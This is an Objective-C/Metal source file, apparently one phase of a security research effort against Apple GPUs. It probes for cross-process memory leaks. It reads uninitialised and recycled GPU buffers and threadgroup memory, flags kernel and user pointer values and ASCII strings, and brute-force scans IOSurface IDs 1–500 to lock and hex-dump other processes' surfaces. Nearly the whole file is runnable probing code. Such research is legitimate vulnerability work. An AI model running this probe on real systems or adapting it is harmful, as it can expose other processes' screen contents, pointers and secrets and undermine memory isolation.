// gpu_uninit_probe.m — Test if GPU buffers contain uninitialized data from other processes
// Phase 14.1: Metal shared memory probing
// Build: clang -framework Metal -framework Foundation -framework IOSurface -o gpu_uninit_probe gpu_uninit_probe.m
// Run: ./gpu_uninit_probe

#import <Metal/Metal.h>
#import <Foundation/Foundation.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <mach/mach.h>

// Hex dump helper
static void hexdump(const uint8_t *data, size_t len, const char *label) {
    printf("=== %s (%zu bytes) ===\n", label, len);
    size_t interesting = 0;
    for (size_t i = 0; i < len; i++) {
        if (data[i] != 0) interesting++;
    }
    printf("Non-zero bytes: %zu / %zu (%.1f%%)\n", interesting, len, 100.0 * interesting / len);

    // Print first 256 bytes and any non-zero regions
    size_t printed = 0;
    for (size_t i = 0; i < len && printed < 512; i += 16) {
        int has_data = 0;
        for (size_t j = i; j < i + 16 && j < len; j++) {
            if (data[j] != 0) { has_data = 1; break; }
        }
        if (has_data || i < 256) {
            printf("  %08zx: ", i);
            for (size_t j = i; j < i + 16 && j < len; j++) {
                printf("%02x ", data[j]);
            }
            printf(" |");
            for (size_t j = i; j < i + 16 && j < len; j++) {
                printf("%c", (data[j] >= 0x20 && data[j] < 0x7f) ? data[j] : '.');
            }
            printf("|\n");
            printed++;
        }
    }
    printf("\n");
}

// Check for patterns that suggest leaked data
static void analyze_buffer(const uint8_t *data, size_t len, const char *label) {
    size_t nonzero = 0;
    size_t ascii_runs = 0;
    size_t current_ascii = 0;
    size_t pointer_like = 0;

    for (size_t i = 0; i < len; i++) {
        if (data[i] != 0) nonzero++;
        if (data[i] >= 0x20 && data[i] < 0x7f) {
            current_ascii++;
            if (current_ascii >= 4) ascii_runs++;
        } else {
            current_ascii = 0;
        }
    }

    // Check for pointer-like values (8-byte aligned, kernel or userspace range)
    for (size_t i = 0; i + 8 <= len; i += 8) {
        uint64_t val = *(uint64_t *)(data + i);
        if (val == 0) continue;
        // Kernel pointer range (0xffff...)
        if ((val >> 48) == 0xffff) pointer_like++;
        // Userspace pointer range (reasonable heap/stack)
        if (val >= 0x100000000ULL && val < 0x800000000000ULL) pointer_like++;
    }

    printf("[ANALYSIS] %s:\n", label);
    printf("  Non-zero: %zu/%zu (%.1f%%)\n", nonzero, len, 100.0 * nonzero / len);
    printf("  ASCII runs (4+ chars): %zu\n", ascii_runs);
    printf("  Pointer-like values: %zu\n", pointer_like);
    if (nonzero > 0) {
        printf("  ** INTERESTING: Buffer contains non-zero data **\n");
        if (pointer_like > 0) printf("  ** CRITICAL: Pointer-like values detected **\n");
        if (ascii_runs > 10) printf("  ** CRITICAL: Significant ASCII content detected **\n");
    }
    printf("\n");
}

// Test 1: Allocate shared buffer, check for uninitialized data
static void test_shared_buffer_uninit(id<MTLDevice> device) {
    printf("\n========================================\n");
    printf("TEST 1: Shared buffer uninitialized data\n");
    printf("========================================\n");

    // Allocate various sizes
    size_t sizes[] = {4096, 65536, 1048576, 16777216}; // 4K, 64K, 1M, 16M

    for (int s = 0; s < 4; s++) {
        size_t size = sizes[s];
        // Use storageModeShared — CPU+GPU accessible, no explicit zeroing guaranteed
        id<MTLBuffer> buf = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
        if (!buf) {
            printf("[SKIP] Failed to allocate shared buffer of %zu bytes\n", size);
            continue;
        }

        uint8_t *ptr = (uint8_t *)[buf contents];
        char label[128];
        snprintf(label, sizeof(label), "Shared buffer %zu bytes (initial)", size);
        analyze_buffer(ptr, size, label);
        if (size <= 65536) hexdump(ptr, size < 512 ? size : 512, label);

        buf = nil; // Release
    }
}

// Test 2: Allocate, write pattern, release, reallocate — check for stale data
static void test_realloc_stale(id<MTLDevice> device) {
    printf("\n========================================\n");
    printf("TEST 2: Realloc stale data check\n");
    printf("========================================\n");

    size_t size = 1048576; // 1MB

    // Phase A: Allocate and fill with recognizable pattern
    printf("Phase A: Writing pattern 0xDEADBEEF...\n");
    id<MTLBuffer> buf1 = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
    if (!buf1) { printf("[SKIP] Alloc failed\n"); return; }

    uint32_t *p1 = (uint32_t *)[buf1 contents];
    for (size_t i = 0; i < size / 4; i++) {
        p1[i] = 0xDEADBEEF;
    }

    // Get the address for reference
    void *addr1 = [buf1 contents];
    printf("Buffer 1 address: %p\n", addr1);
    buf1 = nil; // Release

    // Phase B: Reallocate same size, check contents
    printf("Phase B: Reallocating same size...\n");
    for (int attempt = 0; attempt < 5; attempt++) {
        id<MTLBuffer> buf2 = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
        if (!buf2) continue;

        uint8_t *p2 = (uint8_t *)[buf2 contents];
        void *addr2 = [buf2 contents];

        // Check if we got same virtual address
        int same_addr = (addr1 == addr2);

        // Check for our pattern
        uint32_t *u32 = (uint32_t *)p2;
        size_t deadbeef_count = 0;
        for (size_t i = 0; i < size / 4; i++) {
            if (u32[i] == 0xDEADBEEF) deadbeef_count++;
        }

        char label[128];
        snprintf(label, sizeof(label), "Realloc attempt %d (addr=%p, same=%s, pattern=%zu/%zu)",
                 attempt, addr2, same_addr ? "YES" : "no", deadbeef_count, size/4);
        analyze_buffer(p2, size, label);

        if (deadbeef_count > 0) {
            printf("  ** FINDING: Stale data detected! %zu of %zu dwords still contain 0xDEADBEEF **\n",
                   deadbeef_count, size / 4);
            hexdump(p2, 256, "Stale data sample");
        }

        buf2 = nil;
    }
}

// Test 3: GPU compute shader reads — check if GPU sees uninitialized data differently
static void test_gpu_compute_read(id<MTLDevice> device) {
    printf("\n========================================\n");
    printf("TEST 3: GPU compute shader read of uninit\n");
    printf("========================================\n");

    NSError *error = nil;

    // Metal shader that copies input buffer to output buffer (GPU-side read)
    NSString *shaderSrc = @
    "#include <metal_stdlib>\n"
    "using namespace metal;\n"
    "kernel void read_uninit(\n"
    "    device uint *input [[buffer(0)]],\n"
    "    device uint *output [[buffer(1)]],\n"
    "    uint id [[thread_position_in_grid]]) {\n"
    "    output[id] = input[id];\n"
    "}\n"
    "kernel void read_private_uninit(\n"
    "    device uint *output [[buffer(0)]],\n"
    "    uint id [[thread_position_in_grid]]) {\n"
    "    // Declare threadgroup memory (not initialized by Metal spec)\n"
    "    threadgroup uint shared_mem[256];\n"
    "    // Read without writing first\n"
    "    if (id < 256) {\n"
    "        output[id] = shared_mem[id];\n"
    "    }\n"
    "}\n"
    "kernel void scan_for_patterns(\n"
    "    device uint *input [[buffer(0)]],\n"
    "    device atomic_uint *counters [[buffer(1)]],\n"
    "    uint id [[thread_position_in_grid]]) {\n"
    "    uint val = input[id];\n"
    "    // Count non-zero values\n"
    "    if (val != 0) atomic_fetch_add_explicit(&counters[0], 1, memory_order_relaxed);\n"
    "    // Count pointer-like values\n"
    "    if (val > 0x10000 && val != 0xFFFFFFFF) atomic_fetch_add_explicit(&counters[1], 1, memory_order_relaxed);\n"
    "    // Count ASCII-like values\n"
    "    uint b0 = val & 0xFF, b1 = (val>>8)&0xFF, b2 = (val>>16)&0xFF, b3 = (val>>24)&0xFF;\n"
    "    if (b0>=0x20 && b0<0x7f && b1>=0x20 && b1<0x7f) atomic_fetch_add_explicit(&counters[2], 1, memory_order_relaxed);\n"
    "}\n";

    id<MTLLibrary> library = [device newLibraryWithSource:shaderSrc options:nil error:&error];
    if (!library) {
        printf("[ERROR] Shader compile failed: %s\n", [[error description] UTF8String]);
        return;
    }

    id<MTLCommandQueue> queue = [device newCommandQueue];

    // Test 3a: Read uninitialized shared buffer via GPU
    printf("\n--- Test 3a: GPU read of uninit shared buffer ---\n");
    {
        size_t count = 262144; // 1M bytes = 256K uint
        size_t size = count * sizeof(uint32_t);

        // Input: uninit shared buffer (DO NOT write to it)
        id<MTLBuffer> input = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
        // Output: zeroed
        id<MTLBuffer> output = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
        memset([output contents], 0, size);

        id<MTLFunction> func = [library newFunctionWithName:@"read_uninit"];
        id<MTLComputePipelineState> pipeline = [device newComputePipelineStateWithFunction:func error:&error];

        id<MTLCommandBuffer> cmdBuf = [queue commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cmdBuf computeCommandEncoder];
        [enc setComputePipelineState:pipeline];
        [enc setBuffer:input offset:0 atIndex:0];
        [enc setBuffer:output offset:0 atIndex:1];
        [enc dispatchThreads:MTLSizeMake(count, 1, 1) threadsPerThreadgroup:MTLSizeMake(256, 1, 1)];
        [enc endEncoding];
        [cmdBuf commit];
        [cmdBuf waitUntilCompleted];

        if (cmdBuf.error) {
            printf("[ERROR] GPU compute failed: %s\n", [[cmdBuf.error description] UTF8String]);
        } else {
            analyze_buffer((uint8_t *)[output contents], size, "GPU-read uninit shared (1MB)");
            // Also check the CPU view of input (should be same)
            analyze_buffer((uint8_t *)[input contents], size, "CPU view of same uninit buffer");
        }
    }

    // Test 3b: Read uninitialized threadgroup memory
    printf("\n--- Test 3b: GPU threadgroup memory (uninit) ---\n");
    {
        size_t size = 256 * sizeof(uint32_t);
        id<MTLBuffer> output = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
        memset([output contents], 0, size);

        id<MTLFunction> func = [library newFunctionWithName:@"read_private_uninit"];
        id<MTLComputePipelineState> pipeline = [device newComputePipelineStateWithFunction:func error:&error];

        // Run multiple times to see if different data appears
        for (int run = 0; run < 5; run++) {
            memset([output contents], 0, size);

            id<MTLCommandBuffer> cmdBuf = [queue commandBuffer];
            id<MTLComputeCommandEncoder> enc = [cmdBuf computeCommandEncoder];
            [enc setComputePipelineState:pipeline];
            [enc setBuffer:output offset:0 atIndex:0];
            [enc dispatchThreads:MTLSizeMake(256, 1, 1) threadsPerThreadgroup:MTLSizeMake(256, 1, 1)];
            [enc endEncoding];
            [cmdBuf commit];
            [cmdBuf waitUntilCompleted];

            if (!cmdBuf.error) {
                char label[64];
                snprintf(label, sizeof(label), "Threadgroup uninit run %d", run);
                analyze_buffer((uint8_t *)[output contents], size, label);
                // Dump if non-zero
                uint8_t *p = (uint8_t *)[output contents];
                int has_data = 0;
                for (size_t i = 0; i < size; i++) if (p[i]) { has_data = 1; break; }
                if (has_data) hexdump(p, size, label);
            }
        }
    }

    // Test 3c: Large private buffer — GPU only, then blit to shared
    printf("\n--- Test 3c: Private (GPU-only) buffer uninit ---\n");
    {
        size_t count = 1048576; // 4MB
        size_t size = count * sizeof(uint32_t);

        // Private buffer: GPU-only, never touched by CPU
        id<MTLBuffer> privateBuf = [device newBufferWithLength:size options:MTLResourceStorageModePrivate];
        // Shared output
        id<MTLBuffer> output = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
        memset([output contents], 0, size);

        if (privateBuf && output) {
            // Blit private → shared to read GPU-only memory
            id<MTLCommandBuffer> cmdBuf = [queue commandBuffer];
            id<MTLBlitCommandEncoder> blit = [cmdBuf blitCommandEncoder];
            [blit copyFromBuffer:privateBuf sourceOffset:0 toBuffer:output destinationOffset:0 size:size];
            [blit endEncoding];
            [cmdBuf commit];
            [cmdBuf waitUntilCompleted];

            if (!cmdBuf.error) {
                analyze_buffer((uint8_t *)[output contents], size, "Private buffer blit (4MB)");
                // Check first 512 bytes
                uint8_t *p = (uint8_t *)[output contents];
                int has_data = 0;
                for (size_t i = 0; i < size; i++) if (p[i]) { has_data = 1; break; }
                if (has_data) {
                    hexdump(p, 512, "Private buffer sample");
                }
            } else {
                printf("[ERROR] Blit failed: %s\n", [[cmdBuf.error description] UTF8String]);
            }
        }
    }
}

// Test 4: Rapid alloc/free cycle to increase chance of getting stale pages
static void test_rapid_cycle(id<MTLDevice> device) {
    printf("\n========================================\n");
    printf("TEST 4: Rapid alloc/free cycle (100 rounds)\n");
    printf("========================================\n");

    size_t size = 4 * 1048576; // 4MB
    int found_stale = 0;

    for (int round = 0; round < 100; round++) {
        id<MTLBuffer> buf = [device newBufferWithLength:size options:MTLResourceStorageModeShared];
        if (!buf) continue;

        uint8_t *p = (uint8_t *)[buf contents];
        size_t nonzero = 0;
        for (size_t i = 0; i < size; i += 64) { // Sample every 64 bytes
            if (p[i] != 0) nonzero++;
        }

        if (nonzero > 0) {
            found_stale++;
            char label[64];
            snprintf(label, sizeof(label), "Stale data round %d", round);
            printf("[FINDING] Round %d: %zu non-zero samples in %zu\n", round, nonzero, size / 64);
            analyze_buffer(p, size < 4096 ? size : 4096, label);
            hexdump(p, 512, label);
        }

        buf = nil;
    }

    printf("[RESULT] Rapid cycle: %d of 100 rounds had non-zero data\n\n", found_stale);
}

// Test 5: IOSurface-backed texture — check for cross-process data
static void test_iosurface_gpu(id<MTLDevice> device) {
    printf("\n========================================\n");
    printf("TEST 5: IOSurface-backed GPU texture\n");
    printf("========================================\n");

    // Create IOSurface
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @1024,
        (id)kIOSurfaceHeight: @1024,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241), // BGRA
    };

    IOSurfaceRef surface = IOSurfaceCreate((CFDictionaryRef)props);
    if (!surface) {
        printf("[SKIP] IOSurfaceCreate failed\n");
        return;
    }

    uint32_t surfaceID = IOSurfaceGetID(surface);
    printf("Created IOSurface ID: %u, size: %zu bytes\n", surfaceID, IOSurfaceGetAllocSize(surface));

    // Check IOSurface contents before GPU access
    IOSurfaceLock(surface, kIOSurfaceLockReadOnly, NULL);
    void *baseAddr = IOSurfaceGetBaseAddress(surface);
    size_t surfSize = IOSurfaceGetAllocSize(surface);
    analyze_buffer((uint8_t *)baseAddr, surfSize < 65536 ? surfSize : 65536, "IOSurface initial (CPU view)");
    IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, NULL);

    // Create Metal texture from IOSurface
    MTLTextureDescriptor *desc = [MTLTextureDescriptor texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                                                   width:1024
                                                                                  height:1024
                                                                                mipmapped:NO];
    desc.usage = MTLTextureUsageShaderRead | MTLTextureUsageShaderWrite;
    id<MTLTexture> texture = [device newTextureWithDescriptor:desc iosurface:surface plane:0];

    if (!texture) {
        printf("[SKIP] Metal texture from IOSurface failed\n");
        CFRelease(surface);
        return;
    }

    printf("Metal texture created from IOSurface: %ux%u\n", (uint32_t)[texture width], (uint32_t)[texture height]);

    // Read texture data via GPU blit to buffer
    size_t texSize = 1024 * 1024 * 4;
    id<MTLBuffer> readback = [device newBufferWithLength:texSize options:MTLResourceStorageModeShared];
    memset([readback contents], 0xAA, texSize); // Fill with sentinel

    id<MTLCommandQueue> queue = [device newCommandQueue];
    id<MTLCommandBuffer> cmdBuf = [queue commandBuffer];
    id<MTLBlitCommandEncoder> blit = [cmdBuf blitCommandEncoder];
    [blit copyFromTexture:texture
              sourceSlice:0
              sourceLevel:0
             sourceOrigin:MTLOriginMake(0, 0, 0)
               sourceSize:MTLSizeMake(1024, 1024, 1)
                 toBuffer:readback
        destinationOffset:0
   destinationBytesPerRow:1024 * 4
 destinationBytesPerImage:0];
    [blit endEncoding];
    [cmdBuf commit];
    [cmdBuf waitUntilCompleted];

    if (!cmdBuf.error) {
        uint8_t *p = (uint8_t *)[readback contents];
        // Check if we got anything other than our 0xAA sentinel or zeros
        size_t sentinel = 0, zeros = 0, other = 0;
        for (size_t i = 0; i < texSize; i++) {
            if (p[i] == 0xAA) sentinel++;
            else if (p[i] == 0) zeros++;
            else other++;
        }
        printf("GPU texture readback: sentinel=0xAA: %zu, zeros: %zu, other: %zu\n", sentinel, zeros, other);
        if (other > 0) {
            printf("[FINDING] Non-sentinel, non-zero data in GPU texture readback!\n");
            analyze_buffer(p, 4096, "GPU texture readback sample");
            hexdump(p, 512, "Texture readback");
        }
    } else {
        printf("[ERROR] Texture blit failed: %s\n", [[cmdBuf.error description] UTF8String]);
    }

    // Test: IOSurfaceLookup by sequential IDs (can we find other processes' surfaces?)
    printf("\n--- IOSurface ID scan (nearby IDs) ---\n");
    int found_foreign = 0;
    for (uint32_t id_try = (surfaceID > 10 ? surfaceID - 10 : 1); id_try <= surfaceID + 10; id_try++) {
        if (id_try == surfaceID) continue; // Skip our own
        IOSurfaceRef foreign = IOSurfaceLookup(id_try);
        if (foreign) {
            found_foreign++;
            printf("[FINDING] IOSurfaceLookup(%u) succeeded! size=%zu, seed=%u\n",
                   id_try, IOSurfaceGetAllocSize(foreign), IOSurfaceGetSeed(foreign));

            // Can we read its contents?
            IOSurfaceLock(foreign, kIOSurfaceLockReadOnly, NULL);
            void *fAddr = IOSurfaceGetBaseAddress(foreign);
            size_t fSize = IOSurfaceGetAllocSize(foreign);
            if (fAddr && fSize > 0) {
                printf("[CRITICAL] Can READ foreign IOSurface %u (%zu bytes)!\n", id_try, fSize);
                analyze_buffer((uint8_t *)fAddr, fSize < 4096 ? fSize : 4096, "Foreign IOSurface data");
                hexdump((uint8_t *)fAddr, fSize < 256 ? fSize : 256, "Foreign IOSurface");
            }
            IOSurfaceUnlock(foreign, kIOSurfaceLockReadOnly, NULL);
            CFRelease(foreign);
        }
    }
    printf("Foreign IOSurfaces found: %d (scanned %u-%u, ours=%u)\n",
           found_foreign, surfaceID > 10 ? surfaceID - 10 : 1, surfaceID + 10, surfaceID);

    CFRelease(surface);
}

// Test 6: Wider IOSurface ID scan
static void test_iosurface_wide_scan(id<MTLDevice> device) {
    printf("\n========================================\n");
    printf("TEST 6: Wide IOSurface ID scan (1-500)\n");
    printf("========================================\n");

    int found = 0;
    int readable = 0;
    size_t total_leaked = 0;

    for (uint32_t id_try = 1; id_try <= 500; id_try++) {
        IOSurfaceRef surface = IOSurfaceLookup(id_try);
        if (surface) {
            found++;
            size_t allocSize = IOSurfaceGetAllocSize(surface);
            uint32_t width = (uint32_t)IOSurfaceGetWidth(surface);
            uint32_t height = (uint32_t)IOSurfaceGetHeight(surface);
            OSType pixfmt = IOSurfaceGetPixelFormat(surface);

            printf("[FOUND] ID %3u: %ux%u, fmt=0x%08x, alloc=%zu bytes\n",
                   id_try, width, height, pixfmt, allocSize);

            IOSurfaceLock(surface, kIOSurfaceLockReadOnly, NULL);
            void *addr = IOSurfaceGetBaseAddress(surface);
            if (addr && allocSize > 0) {
                // Check for non-zero data
                uint8_t *p = (uint8_t *)addr;
                size_t nonzero = 0;
                for (size_t i = 0; i < allocSize && i < 65536; i++) {
                    if (p[i] != 0) nonzero++;
                }
                if (nonzero > 0) {
                    readable++;
                    total_leaked += allocSize;
                    printf("  [READABLE] %zu non-zero bytes in first 64K\n", nonzero);
                    if (found <= 5) { // Dump first 5
                        hexdump(p, allocSize < 256 ? allocSize : 256, "Foreign surface data");
                    }
                }
            }
            IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, NULL);
            CFRelease(surface);
        }
    }

    printf("\n[RESULT] IOSurface wide scan: %d found, %d readable with data, ~%zu bytes potentially leaked\n",
           found, readable, total_leaked);
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("GPU Memory Probe — Phase 14.1\n");
        printf("Target: Apple M5 (T8142), macOS 26\n");
        printf("PID: %d, UID: %d\n\n", getpid(), getuid());

        id<MTLDevice> device = MTLCreateSystemDefaultDevice();
        if (!device) {
            printf("[FATAL] No Metal device found\n");
            return 1;
        }
        printf("Metal device: %s\n", [[device name] UTF8String]);
        printf("Max buffer length: %lu MB\n", [device maxBufferLength] / 1048576);
        printf("Recommended working set: %lu MB\n\n", [device recommendedMaxWorkingSetSize] / 1048576);

        // Run all tests
        test_shared_buffer_uninit(device);
        test_realloc_stale(device);
        test_gpu_compute_read(device);
        test_rapid_cycle(device);
        test_iosurface_gpu(device);
        test_iosurface_wide_scan(device);

        printf("\n========================================\n");
        printf("GPU Memory Probe complete.\n");
        printf("========================================\n");
    }
    return 0;
}
